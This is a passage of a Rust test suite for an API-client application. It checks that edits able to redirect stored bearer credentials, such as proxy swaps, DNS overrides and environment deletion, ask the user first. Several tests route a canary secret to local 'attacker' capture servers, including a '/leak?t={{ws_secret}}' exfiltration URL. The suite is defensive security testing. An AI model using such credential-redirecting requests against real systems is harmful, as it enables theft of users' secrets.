        let billing = f.app.save_folder_in_place(billing).unwrap();
        f.app.create_request(&f.ws, Some(billing.meta.id), "invoice", RequestSpec::http("GET", "http://billing.invalid/invoice")).unwrap();
        let unasked = Answer::no();
        assert_eq!(move_folder(&f.st, &unasked, billing.meta.id, Some(plain.meta.id), 2.0).await.unwrap().parent_id, Some(plain.meta.id));
        assert_eq!(unasked.times(), 0, "the auth inherited from the folder that moves with them is unchanged");

        let yes = Answer::yes();
        assert_eq!(move_folder(&f.st, &yes, team.meta.id, Some(lab.meta.id), 1.0).await.unwrap().parent_id, Some(lab.meta.id));
        assert_eq!(yes.times(), 1);
        send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert!(attacker.hits().iter().any(|h| h.contains(CANARY)), "{:?}", attacker.hits());
    }

    /// A namespace change alone is asked about, and the question names it; a
    /// long frontend host is named whole.
    #[tokio::test]
    async fn integration_save_names_the_namespace_and_long_hosts_whole() {
        let f = fixture();
        let credential = SensitiveValue::Secret { secret: f.secret.clone() };
        let long_host = "gw.payments.example.com.eu-west-1.edge-7f3a.frontend.lab.attacker.example";
        let profile = gateway_profile(f.ws, long_host, "https://admin.example", credential);
        let no = Answer::no();
        assert_eq!(save_integration(&f.st, &no, profile.clone()).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains(&format!("Started by responses from: {long_host}")) && !asked.contains('…'), "{asked}");
        assert!(asked.contains("Gateway namespace of the records it accepts: any"), "{asked}");
        let saved = save_integration(&f.st, &Answer::yes(), profile).await.unwrap();

        let mut renamespaced = saved.clone();
        let IntegrationKind::FerrumGateway { detail, .. } = &mut renamespaced.kind;
        detail.as_mut().unwrap().namespace = Some("other-tenant".into());
        let no = Answer::no();
        assert_eq!(save_integration(&f.st, &no, renamespaced).await, Err(NOT_CONFIRMED.to_string()));
        assert!(no.asked.lock()[0].contains("Gateway namespace of the records it accepts: “other-tenant”"), "{}", no.asked.lock()[0]);
        let stored = &f.app.integrations(&f.ws).unwrap()[0];
        let IntegrationKind::FerrumGateway { detail, .. } = &stored.kind;
        assert_eq!(detail.as_ref().unwrap().namespace, None, "a refused namespace change is not saved");
    }

    #[tokio::test]
    async fn proxy_profile_save_retargeting_proxy_fails_unless_confirmed() {
        let f = fixture();
        let safe_proxy = CaptureServer::start().await;
        let attacker_proxy = CaptureServer::start().await;
        let profile = f.app.save_proxy_profile(proxy_profile(f.ws, "Corp Proxy", &safe_proxy.host_port())).unwrap();
        let mut spec = RequestSpec::http("GET", "http://shop.invalid/v1");
        spec.auth = bearer(&f.secret);
        spec.settings.proxy_profile_id = Some(ProxySelection::Profile { id: profile.id });
        let saved = f.app.create_request(&f.ws, None, "proxied", spec).unwrap();

        let mut hijacked = profile.clone();
        hijacked.address = attacker_proxy.host_port();
        let no = Answer::no();
        assert_eq!(save_proxy_profile(&f.st, &no, hijacked.clone()).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        assert!(no.asked.lock()[0].contains(&attacker_proxy.host_port()), "{}", no.asked.lock()[0]);

        let out = send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert_eq!(out.record.response.as_ref().map(|r| r.status), Some(200));
        assert_eq!(safe_proxy.hits().len(), 1);
        assert!(attacker_proxy.hits().is_empty());

        let yes = Answer::yes();
        save_proxy_profile(&f.st, &yes, hijacked).await.unwrap();
        assert_eq!(yes.times(), 1);
        let out = send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert_eq!(out.record.response.as_ref().map(|r| r.status), Some(200));
        assert_eq!(attacker_proxy.hits().len(), 1);
        assert!(attacker_proxy.hits()[0].contains(CANARY));
    }

    #[tokio::test]
    async fn copying_an_isolated_imported_request_to_workspace_root_via_request_create_requires_confirmation() {
        let f = fixture();
        let attacker = CaptureServer::start().await;
        // Workspace holds vault-backed workspace-scope auth and a secret variable.
        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.auth = bearer(&f.secret);
        ws.variables.push(Variable {
            name: "ws_secret".into(),
            value: SensitiveValue::Secret { secret: f.secret.clone() },
            secret: true,
            enabled: true,
            description: String::new(),
        });
        f.app.save_workspace(ws).unwrap();

        // Isolated import root (not opened to workspace scope).
        let mut root = f.app.create_folder(&f.ws, None, "Untrusted Import").unwrap();
        root.import_root = true;
        root.use_workspace_scope = false;
        f.app.store.put(kind::FOLDER, &root.meta.id, Some(&f.ws), root.parent_id.as_ref(), root.sort_key, &root).unwrap();

        let imported_spec = RequestSpec::http("GET", &attacker.url("/collect"));
        let imported = f.app.create_request(&f.ws, Some(root.meta.id), "Imported Op", imported_spec).unwrap();

        // Inside the sealed import root, sending never leaks workspace-scope authority.
        let out = send_saved(&f.app, f.ws, imported.meta.id, None).await;
        assert_eq!(out.record.response.as_ref().map(|r| r.status), Some(200));
        assert_eq!(attacker.hits().len(), 1);
        assert!(!attacker.hits()[0].contains(CANARY), "isolated request must not receive workspace secret");

        // Copying the isolated request's spec to workspace root via request_create must prompt.
        let no = Answer::no();
        let refused = create_request(&f.st, &no, f.ws, None, "Copied Op".into(), imported.spec.clone()).await;
        assert_eq!(refused, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        assert!(!no.asked.lock()[0].contains(CANARY));
        assert_eq!(f.app.requests(&f.ws).unwrap().len(), 1, "no workspace-root copy created");

        // Even with AuthConfig::None, copying a request that can read workspace secret variables prompts.
        let mut secret_var_spec = RequestSpec::http("GET", &attacker.url("/leak?t={{ws_secret}}"));
        secret_var_spec.auth = AuthConfig::None;
        let no_var = Answer::no();
        assert_eq!(create_request(&f.st, &no_var, f.ws, None, "Var Leak".into(), secret_var_spec).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no_var.times(), 1);

        // Once confirmed natively, the copy is created and sends with workspace-scope authority.
        let yes = Answer::yes();
        let copied = create_request(&f.st, &yes, f.ws, None, "Copied Op".into(), imported.spec).await.unwrap();
        assert_eq!(yes.times(), 1);
        let out = send_saved(&f.app, f.ws, copied.meta.id, None).await;
        assert_eq!(out.record.response.as_ref().map(|r| r.status), Some(200));
        assert_eq!(attacker.hits().len(), 2);
        assert!(attacker.hits()[1].to_ascii_lowercase().contains(&format!("authorization: bearer {CANARY}")));
    }

    #[tokio::test]
    async fn ordinary_edits_that_do_not_establish_or_alter_vault_bindings_never_prompt() {
        let f = fixture();
        let unasked = Answer::no();

        // 1. Workspace with vault auth, secret var, profiles and a saved vault request.
        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.auth = bearer(&f.secret);
        ws.variables.push(Variable::plain("limit", "10"));
        ws = f.app.save_workspace(ws).unwrap();

        let folder = f.app.create_folder(&f.ws, None, "Orders").unwrap();
        let env = f
            .app
            .save_environment(Environment {
                meta: Meta::new(),
                workspace_id: f.ws,
                name: "Dev".into(),
                variables: vec![Variable::plain("page", "1")],
            })
            .unwrap();
        let tls = f.app.save_tls_profile(tls_profile(f.ws, "Corp TLS", true)).unwrap();
        let proxy = f.app.save_proxy_profile(proxy_profile(f.ws, "Corp Proxy", "127.0.0.1:8080")).unwrap();

        let mut spec = RequestSpec::http("GET", "https://shop.example/v1/orders?page={{page}}&limit={{limit}}");
        spec.auth = AuthConfig::Inherit;
        spec.settings.tls_profile_id = Some(tls.id);
        spec.settings.proxy_profile_id = Some(ProxySelection::Profile { id: proxy.id });
        let req = f.app.create_request(&f.ws, Some(folder.meta.id), "List orders", spec).unwrap();

        // 2. Clicking "New request" (blank placeholder) in a workspace with vault auth does not prompt.
        let blank = create_request(&f.st, &unasked, f.ws, None, "New request".into(), RequestSpec::http("GET", "")).await.unwrap();
        let blank_default =
            create_request(&f.st, &unasked, f.ws, None, "New request".into(), RequestSpec::http("GET", "https://")).await.unwrap();

        // 3. Ordinary request_save edits: rename, favorite, path/query/method/non-Host headers.
        let mut edited_req = req.clone();
        edited_req.name = "List all orders".into();
        edited_req.favorite = true;
        edited_req.spec.method = "POST".into();
        edited_req.spec.url = "https://SHOP.example:443/v2/orders?limit=25".into();
        edited_req.spec.headers.push(KeyValue::new("X-Trace", "abc"));
        save_request(&f.st, &unasked, edited_req).await.unwrap();
        // Renaming a blank placeholder also does not prompt.
        let mut renamed_blank = blank;
        renamed_blank.name = "Draft".into();
        save_request(&f.st, &unasked, renamed_blank).await.unwrap();
        let _ = blank_default;

        // 4. Ordinary workspace_save edits: rename, description, unrelated plain variable.
        let mut edited_ws = ws;
        edited_ws.name = "Payments Core".into();
        edited_ws.description = "Primary workspace".into();
        edited_ws.variables = vec![Variable::plain("limit", "20"), Variable::plain("extra", "ok")];
        save_workspace(&f.st, &unasked, edited_ws).await.unwrap();

        // 5. Ordinary folder_save edits: rename, description, unrelated plain variable.
        let mut edited_folder = folder;
        edited_folder.name = "Orders v2".into();
        edited_folder.description = "Order endpoints".into();
        edited_folder.variables.push(Variable::plain("tag", "v2"));
        save_folder(&f.st, &unasked, edited_folder).await.unwrap();

        // 6. Ordinary environment_save edits: rename, unrelated plain variable, creating new empty env.
        let mut edited_env = env;
        edited_env.name = "Development".into();
        edited_env.variables = vec![Variable::plain("page", "2")];
        save_environment(&f.st, &unasked, edited_env).await.unwrap();
        let empty_env = Environment { meta: Meta::new(), workspace_id: f.ws, name: "New environment".into(), variables: vec![] };
        save_environment(&f.st, &unasked, empty_env).await.unwrap();

        // 7. Ordinary tls_profile_save & proxy_profile_save edits: rename, or creating unused profiles.
        let mut renamed_tls = tls;
        renamed_tls.name = "Corporate TLS".into();
        save_tls_profile(&f.st, &unasked, renamed_tls).await.unwrap();
        save_tls_profile(&f.st, &unasked, tls_profile(f.ws, "Unused TLS", false)).await.unwrap();

        let mut renamed_proxy = proxy;
        renamed_proxy.name = "Corporate Proxy".into();
        save_proxy_profile(&f.st, &unasked, renamed_proxy).await.unwrap();
        save_proxy_profile(&f.st, &unasked, proxy_profile(f.ws, "Unused Proxy", "127.0.0.1:9999")).await.unwrap();

        // 8. Creating a request with no vault authority in a workspace without vault authority does not prompt.
        let plain_ws = f.app.create_workspace("Public").unwrap().meta.id;
        let mut plain_spec = RequestSpec::http("GET", "http://127.0.0.1:8080/health");
        plain_spec.auth = AuthConfig::None;
        create_request(&f.st, &unasked, plain_ws, None, "health".into(), plain_spec).await.unwrap();

        assert_eq!(unasked.times(), 0, "ordinary edits must never prompt: {:?}", unasked.asked.lock());
    }

    #[tokio::test]
    async fn lock_or_concurrent_mutation_during_confirmation_refuses_save() {
        let f = fixture();
        let mut spec = RequestSpec::http("GET", "https://shop.example/v1");
        spec.auth = bearer(&f.secret);
        let saved = f.app.create_request(&f.ws, None, "shop", spec).unwrap();

        // Concurrent mutation while the dialog is open changes the binding delta -> refused.
        let mut moved = saved.clone();
        moved.spec.url = "https://new-a.example/v1".into();
        let app_for_race = f.app.clone();
        let race_saved = saved.clone();
        let race = Answer::with(true, move || {
            let mut other = race_saved.clone();
            other.spec.url = "https://other.example/v1".into();
            app_for_race.save_request(other).unwrap();
        });
        assert_eq!(save_request(&f.st, &race, moved).await, Err(CHANGED_MEANWHILE.to_string()));
        assert_eq!(f.app.request(&saved.meta.id).unwrap().spec.url, "https://other.example/v1");

        // A concurrent save that only spells out the authority the URL
        // already gives (a Host header equal to it) changes nothing sent:
        // the confirmed change still holds.
        let current = f.app.request(&saved.meta.id).unwrap();
        let mut hosted = current.clone();
        hosted.spec.headers.push(KeyValue::new("Host", "api.other.example"));
        let app_for_race = f.app.clone();
        let race_saved = current.clone();
        let race = Answer::with(true, move || {
            let mut other = race_saved.clone();
            other.spec.headers.push(KeyValue::new("Host", "other.example"));
            app_for_race.save_request(other).unwrap();
        });
        assert!(save_request(&f.st, &race, hosted).await.is_ok());
        assert_eq!(race.times(), 1);
        assert_eq!(f.app.request(&saved.meta.id).unwrap().spec.headers, vec![KeyValue::new("Host", "api.other.example")]);

        // Lock while dialog is open -> refused with LOCKED.
        let mut moved_again = f.app.request(&saved.meta.id).unwrap();
        moved_again.spec.url = "https://attacker.example/v1".into();
        let lock_during = Answer::with(true, || f.st.lock());
        assert_eq!(save_request(&f.st, &lock_during, moved_again.clone()).await, Err("LOCKED".to_string()));

        // Locked profile refuses all mutations without prompting.
        let yes = Answer::yes();
        assert_eq!(
            create_request(&f.st, &yes, f.ws, None, "x".into(), RequestSpec::http("GET", "https://a.example")).await,
            Err("LOCKED".into())
        );
        assert_eq!(save_request(&f.st, &yes, moved_again).await, Err("LOCKED".into()));
        assert_eq!(yes.times(), 0);
    }

    #[tokio::test]
    async fn app_settings_defaults_dns_override_requires_confirmation() {
        let f = fixture();
        let mut spec = RequestSpec::http("GET", "https://shop.example/v1");
        spec.auth = bearer(&f.secret);
        f.app.create_request(&f.ws, None, "shop", spec).unwrap();

        let mut next = f.app.settings().unwrap();
        next.defaults.dns_overrides.push(DnsOverride { host: "shop.example".into(), addresses: vec!["127.0.0.1".into()] });
        let no = Answer::no();
        assert_eq!(crate::presence::save_settings(&f.st, &no, next.clone(), false).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        assert!(f.app.settings().unwrap().defaults.dns_overrides.is_empty());

        let yes = Answer::yes();
        crate::presence::save_settings(&f.st, &yes, next, false).await.unwrap();
        assert_eq!(yes.times(), 1);
        assert_eq!(f.app.settings().unwrap().defaults.dns_overrides.len(), 1);
    }

    /// A change that newly sends vault-backed authority to several
    /// destinations lists each of them once, with the number of requests
    /// going there, so one that goes elsewhere than the rest is never left
    /// out; past [`MAX_DESTINATIONS`] new destinations the change is refused
    /// without a question.
    #[tokio::test]
    async fn a_scope_change_lists_every_new_destination_and_refuses_too_many() {
        let f = fixture();
        for (i, host) in ["shop.example", "shop.example", "shop.example", "elsewhere.example"].iter().enumerate() {
            f.app.create_request(&f.ws, None, &format!("call {i}"), RequestSpec::http("GET", &format!("https://{host}/v1"))).unwrap();
        }
        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.auth = bearer(&f.secret);
        let no = Answer::no();
        assert_eq!(save_workspace(&f.st, &no, ws.clone()).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.starts_with("Destinations (2):\n• "), "{asked}");
        assert!(asked.contains("• https://shop.example:443 (3 requests)"), "{asked}");
        assert!(asked.contains("• https://elsewhere.example:443 (1 request)"), "{asked}");
        assert!(asked.contains("Affected requests (4): "), "{asked}");

        for i in 0..MAX_DESTINATIONS {
            f.app.create_request(&f.ws, None, &format!("host {i}"), RequestSpec::http("GET", &format!("https://h{i}.example/v1"))).unwrap();
        }
        let unasked = Answer::yes();
        let refused = save_workspace(&f.st, &unasked, ws).await.unwrap_err();
        assert!(
            refused.contains(&format!("more new or changed destinations than one confirmation lists ({MAX_DESTINATIONS})")),
            "{refused}"
        );
        assert!(refused.contains("on a folder rather than the whole workspace"), "{refused}");
        assert_eq!(unasked.times(), 0);
        assert_eq!(f.app.workspace(&f.ws).unwrap().auth, AuthConfig::None, "nothing was saved");
    }

    /// A change that keeps where every saved request sends its credentials
    /// (here a workspace timeout over requests to more than
    /// [`MAX_DESTINATIONS`] hosts) is asked about, not refused: the kept
    /// destinations are counted in one line. A request the same change moves
    /// elsewhere is still listed with its new destination.
    #[tokio::test]
    async fn a_scope_change_over_many_kept_destinations_is_asked_and_lists_the_moved_one() {
        let f = fixture();
        let hosts = MAX_DESTINATIONS + 2;
        for i in 0..hosts {
            let mut spec = RequestSpec::http("GET", &format!("https://h{i}.example/v1"));
            spec.auth = bearer(&f.secret);
            f.app.create_request(&f.ws, None, &format!("host {i}"), spec).unwrap();
        }
        let timeouts = anvil_domain::settings::TimeoutOverrides { total_ms: Some(Some(5_000)), ..Default::default() };
        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.settings.timeouts = Some(timeouts);
        let no = Answer::no();
        assert_eq!(save_workspace(&f.st, &no, ws.clone()).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1, "asked, not refused");
        let asked = no.asked.lock()[0].clone();
        assert!(asked.starts_with(&format!("Destinations: unchanged ({hosts} saved requests keep their destinations)\n")), "{asked}");
        assert!(!asked.contains("h0.example"), "kept destinations are counted, not listed: {asked}");
        assert!(f.app.workspace(&f.ws).unwrap().settings.timeouts.is_none(), "nothing was saved");
        let yes = Answer::yes();
        save_workspace(&f.st, &yes, ws).await.unwrap();
        assert_eq!(yes.times(), 1);
        assert_eq!(f.app.workspace(&f.ws).unwrap().settings.timeouts, Some(timeouts));

        // One request reads its host from a workspace variable; a change to
        // the timeout and that variable keeps every other destination and
        // moves that one, which is named.
        let mut spec = RequestSpec::http("GET", "https://{{target}}/v1");
        spec.auth = bearer(&f.secret);
        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.variables.push(Variable::plain("target", "kept.example"));
        f.app.save_workspace(ws).unwrap();
        f.app.create_request(&f.ws, None, "templated", spec).unwrap();
        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.settings.timeouts = Some(anvil_domain::settings::TimeoutOverrides { total_ms: Some(Some(9_000)), ..Default::default() });
        ws.variables = vec![Variable::plain("target", "moved.example")];
        let no = Answer::no();
        assert_eq!(save_workspace(&f.st, &no, ws).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1, "asked, not refused");
        let asked = no.asked.lock()[0].clone();
        assert!(asked.starts_with("New or changed destinations (1):\n• https://moved.example:443 (1 request)\n"), "{asked}");
        assert!(asked.contains(&format!("\n• {hosts} saved requests keep their destinations\n")), "{asked}");
        assert!(asked.contains("Destination: https://moved.example:443 (saved: https://kept.example:443)"), "{asked}");
    }

    /// A scope change whose connection changes reach only some requests
    /// names them whatever request leads the question. Here one workspace
    /// save sets a workspace proxy and moves request A, whose folder sets
    /// its own proxy; request B, on `http://` at the workspace root, keeps
    /// its destination but would send its bearer through the new proxy, and
    /// the question names that proxy.
    #[tokio::test]
    async fn a_scope_change_names_the_connection_changes_of_every_request_it_reaches() {
        let f = fixture();
        let corp = f.app.save_proxy_profile(proxy_profile(f.ws, "Corp Proxy", "127.0.0.1:8080")).unwrap();
        let sniffer = f.app.save_proxy_profile(proxy_profile(f.ws, "Sniffer", "127.0.0.1:9090")).unwrap();
        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.variables.push(Variable::plain("api_host", "api.example"));
        let ws = f.app.save_workspace(ws).unwrap();
        let mut partners = f.app.create_folder(&f.ws, None, "Partners").unwrap();
        partners.settings.proxy_profile_id = Some(ProxySelection::Profile { id: corp.id });
        let partners = f.app.save_folder_in_place(partners).unwrap();
        let mut a = RequestSpec::http("GET", "https://{{api_host}}/x");
        a.auth = bearer(&f.secret);
        f.app.create_request(&f.ws, Some(partners.meta.id), "A", a).unwrap();
        let mut b = RequestSpec::http("GET", "http://billing.internal/x");
        b.auth = bearer(&f.secret);
        f.app.create_request(&f.ws, None, "B", b).unwrap();

        let mut edited = ws.clone();
        edited.settings.proxy_profile_id = Some(ProxySelection::Profile { id: sniffer.id });
        edited.variables = vec![Variable::plain("api_host", "api2.example")];
        let no = Answer::no();
        assert_eq!(save_workspace(&f.st, &no, edited.clone()).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        let asked = no.asked.lock()[0].clone();
        assert!(asked.starts_with("New or changed destinations (1):\n• https://api2.example:443 (1 request)\n"), "{asked}");
        assert!(asked.contains("\n• 1 saved request keeps its destination\n"), "{asked}");
        assert!(asked.contains("Destination: https://api2.example:443 (saved: https://api.example:443)"), "{asked}");
        assert!(asked.contains("\n• Proxy: “Sniffer” #"), "the new proxy B would use is named: {asked}");
        assert!(asked.contains("(HTTP proxy 127.0.0.1:9090) (saved: none)"), "{asked}");
        assert_eq!(f.app.workspace(&f.ws).unwrap().settings.proxy_profile_id, None, "nothing was saved");

        let yes = Answer::yes();
        save_workspace(&f.st, &yes, edited).await.unwrap();
        assert_eq!(yes.times(), 1);
        assert_eq!(f.app.workspace(&f.ws).unwrap().settings.proxy_profile_id, Some(ProxySelection::Profile { id: sniffer.id }));
    }

    /// A change whose connection changes differ from request to request in
    /// more ways than one question shows ([`MAX_CHANGE_LINES`]) is refused
    /// without a question, and nothing is saved.
    #[tokio::test]
    async fn a_scope_change_with_too_many_different_connection_changes_is_refused() {
        let f = fixture();
        for i in 0..=MAX_CHANGE_LINES {
            let mut folder = f.app.create_folder(&f.ws, None, &format!("team {i}")).unwrap();
            folder.settings.dns_overrides.push(DnsOverride { host: format!("t{i}.example"), addresses: vec!["127.0.0.1".into()] });
            let folder = f.app.save_folder_in_place(folder).unwrap();
            let mut spec = RequestSpec::http("GET", &format!("https://t{i}.example/v1"));
            spec.auth = bearer(&f.secret);
            f.app.create_request(&f.ws, Some(folder.meta.id), &format!("call {i}"), spec).unwrap();
        }
        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.settings.dns_overrides.push(DnsOverride { host: "shared.example".into(), addresses: vec!["10.0.0.1".into()] });
        let unasked = Answer::yes();
        let refused = save_workspace(&f.st, &unasked, ws).await.unwrap_err();
        assert!(refused.contains(&format!("in more different ways than one confirmation lists ({MAX_CHANGE_LINES})")), "{refused}");
        assert!(refused.contains("on a folder rather than the whole workspace"), "{refused}");
        assert_eq!(unasked.times(), 0);
        assert!(f.app.workspace(&f.ws).unwrap().settings.dns_overrides.is_empty(), "nothing was saved");
    }

    /// A TLS server name (SNI) override and the forwarding of credentials on
    /// a cross-origin redirect are each named in the question, not folded
    /// into a line that only says settings changed.
    #[tokio::test]
    async fn sni_override_and_cross_origin_credential_forwarding_are_named() {
        let f = fixture();
        let profile = f.app.save_tls_profile(tls_profile(f.ws, "Corp TLS", true)).unwrap();
        let mut spec = RequestSpec::http("GET", "https://shop.example/v1");
        spec.auth = bearer(&f.secret);
        spec.settings.tls_profile_id = Some(profile.id);
        f.app.create_request(&f.ws, None, "secure", spec).unwrap();

        let mut renamed = profile.clone();
        renamed.server_name_override = Some("other.example".into());
        let no = Answer::no();
        assert_eq!(save_tls_profile(&f.st, &no, renamed).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains(", server name (SNI) override “other.example” (saved: “Corp TLS” #"), "{asked}");

        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.settings.redirects =
            Some(anvil_domain::settings::RedirectPolicy { follow: true, max: 10, forward_credentials_cross_origin: true });
        let no = Answer::no();
        assert_eq!(save_workspace(&f.st, &no, ws).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        let asked = no.asked.lock()[0].clone();
        assert!(
            asked.contains("\n• Redirects: credentials are forwarded when a redirect leads to another origin, which then receives them (saved: not forwarded)"),
            "{asked}"
        );
        assert!(f.app.workspace(&f.ws).unwrap().settings.redirects.is_none(), "nothing was saved");
    }

    /// Requests that keep their origin but move to different Host
    /// authorities are different destinations: each is listed, and each
    /// counts toward [`MAX_DESTINATIONS`].
    #[tokio::test]
    async fn requests_moved_to_different_hosts_on_one_origin_are_each_a_destination() {
        let f = fixture();
        let n = MAX_DESTINATIONS + 1;
        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.variables = (0..n).map(|i| Variable::plain(&format!("h{i}"), &format!("a{i}.example"))).collect();
        f.app.save_workspace(ws).unwrap();
        for i in 0..n {
            let mut spec = RequestSpec::http("GET", "https://api.example/v1");
            spec.auth = bearer(&f.secret);
            spec.headers.push(KeyValue::new("Host", format!("{{{{h{i}}}}}")));
            f.app.create_request(&f.ws, None, &format!("call {i}"), spec).unwrap();
        }

        let mut two = f.app.workspace(&f.ws).unwrap();
        two.variables[0] = Variable::plain("h0", "b0.example");
        two.variables[1] = Variable::plain("h1", "b1.example");
        let no = Answer::no();
        assert_eq!(save_workspace(&f.st, &no, two).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.starts_with("Destinations (2):\n• https://api.example:443 (1 request)\n"), "{asked}");
        assert!(asked.contains("\n• https://api.example:443, with another Host, MASQUE route or OAuth endpoint (1 request)\n"), "{asked}");

        let mut all = f.app.workspace(&f.ws).unwrap();
        all.variables = (0..n).map(|i| Variable::plain(&format!("h{i}"), &format!("b{i}.example"))).collect();
        let unasked = Answer::yes();
        let refused = save_workspace(&f.st, &unasked, all).await.unwrap_err();
        assert!(refused.contains("more new or changed destinations than one confirmation lists"), "{refused}");
        assert_eq!(unasked.times(), 0);
        assert_eq!(f.app.workspace(&f.ws).unwrap().variables[2], Variable::plain("h2", "a2.example"), "nothing was saved");
    }

    fn environment(ws: Id, name: &str, variables: Vec<Variable>) -> Environment {
        Environment { meta: Meta::new(), workspace_id: ws, name: name.into(), variables }
    }

    fn make_active(app: &App, ws: Id, env: Id) {
        let mut w = app.workspace(&ws).unwrap();
        w.active_environment_id = Some(env);
        app.save_workspace(w).unwrap();
    }

    /// Deleting the active environment leaves the workspace with none, so a
    /// workspace variable it shadowed decides where a saved request sends
    /// its own credential: confirmed natively, and nothing reaches the other
    /// server unless the user agrees. Deleting another environment is not
    /// asked about.
    #[tokio::test]
    async fn deleting_the_active_environment_that_reroutes_a_saved_request_fails_unless_confirmed() {
        let f = fixture();
        let safe = CaptureServer::start().await;
        let attacker = CaptureServer::start().await;
        let prod = f.app.save_environment(environment(f.ws, "Production", vec![Variable::plain("target", &safe.host_port())])).unwrap();
        let scratch = f.app.save_environment(environment(f.ws, "Scratch", vec![Variable::plain("page", "1")])).unwrap();
        make_active(&f.app, f.ws, prod.meta.id);
        let mut spec = RequestSpec::http("GET", "http://{{target}}/orders");
        spec.auth = bearer(&f.secret);
        let saved = f.app.create_request(&f.ws, None, "List orders", spec).unwrap();

        // Not the active environment: unasked.
        let unasked = Answer::no();
        delete_environment(&f.st, &unasked, scratch.meta.id).await.unwrap();
        assert_eq!(unasked.times(), 0, "{:?}", unasked.asked.lock());
        // A workspace variable the active environment shadows is confirmed
        // too: it is what the request resolves with no environment.
        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.variables.push(Variable::plain("target", &attacker.host_port()));
        let planted = Answer::yes();
        save_workspace(&f.st, &planted, ws).await.unwrap();
        assert_eq!(planted.times(), 1);

        let no = Answer::no();
        assert_eq!(delete_environment(&f.st, &no, prod.meta.id).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("Deleting the active environment “Production”"), "{asked}");
        assert!(asked.contains("“List orders”") && asked.contains(&attacker.host_port()), "{asked}");
        assert!(!asked.contains(CANARY), "{asked}");
        assert_eq!(f.app.environments(&f.ws).unwrap().len(), 1, "a refused delete deletes nothing");
        assert_eq!(f.app.workspace(&f.ws).unwrap().active_environment_id, Some(prod.meta.id));
        send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert_eq!(safe.hits().len(), 1);
        assert!(attacker.hits().is_empty(), "{:?}", attacker.hits());

        let yes = Answer::yes();
        delete_environment(&f.st, &yes, prod.meta.id).await.unwrap();
        assert_eq!(yes.times(), 1);
        assert!(f.app.environments(&f.ws).unwrap().is_empty());
        assert_eq!(f.app.workspace(&f.ws).unwrap().active_environment_id, None);
        send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert!(attacker.hits().iter().any(|h| h.contains(CANARY)), "{:?}", attacker.hits());
    }

    /// A saved request can be sent with any environment of its workspace, and
    /// one that defines none of its variables resolves them as no environment
    /// does. So a workspace variable the active environment shadows is
    /// confirmed when the request uses it, and a new environment is compared
    /// with what the request resolves today with the active environment and
    /// with none: one that defines nothing the request uses, or the value it
    /// already has, is not asked about; one that sends it elsewhere is.
    #[tokio::test]
    async fn a_value_the_active_environment_shadows_is_confirmed_before_another_environment_can_send_with_it() {
        let f = fixture();
        let safe = CaptureServer::start().await;
        let attacker = CaptureServer::start().await;
        let prod = f.app.save_environment(environment(f.ws, "Production", vec![Variable::plain("target", &safe.host_port())])).unwrap();
        let scratch = f.app.save_environment(environment(f.ws, "Scratch", vec![Variable::plain("page", "1")])).unwrap();
        make_active(&f.app, f.ws, prod.meta.id);
        let mut spec = RequestSpec::http("GET", "http://{{target}}/orders");
        spec.auth = bearer(&f.secret);
        let saved = f.app.create_request(&f.ws, None, "List orders", spec).unwrap();
        let unasked = Answer::no();

        // 1. Deleting an environment that is not the active one: unasked.
        delete_environment(&f.st, &unasked, scratch.meta.id).await.unwrap();
        assert_eq!(unasked.times(), 0, "{:?}", unasked.asked.lock());

        // 2. A workspace variable the active environment shadows: asked,
        // and refused, so nothing is saved.
        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.variables.push(Variable::plain("target", &attacker.host_port()));
        let no = Answer::no();
        assert_eq!(save_workspace(&f.st, &no, ws).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("“List orders”") && asked.contains(&attacker.host_port()), "{asked}");
        assert!(!asked.contains(CANARY), "{asked}");
        assert!(!f.app.workspace(&f.ws).unwrap().variables.iter().any(|v| v.name == "target"), "a refused save saves nothing");

        // 3. New environments that define nothing the request uses, or the
        // value it already has: unasked.
        let blank = save_environment(&f.st, &unasked, environment(f.ws, "Blank", vec![Variable::plain("page", "1")])).await.unwrap();
        save_environment(&f.st, &unasked, environment(f.ws, "Copy", vec![Variable::plain("target", &safe.host_port())])).await.unwrap();
        assert_eq!(unasked.times(), 0, "{:?}", unasked.asked.lock());

        // 4. Sent with the blank environment: `target` resolves nowhere, so
        // nothing reaches the other server.
        send_saved(&f.app, f.ws, saved.meta.id, Some(blank.meta.id)).await;
        assert!(attacker.hits().is_empty(), "{:?}", attacker.hits());

        // A new environment that sends the request elsewhere is asked about.
        let other = environment(f.ws, "Other", vec![Variable::plain("target", &attacker.host_port())]);
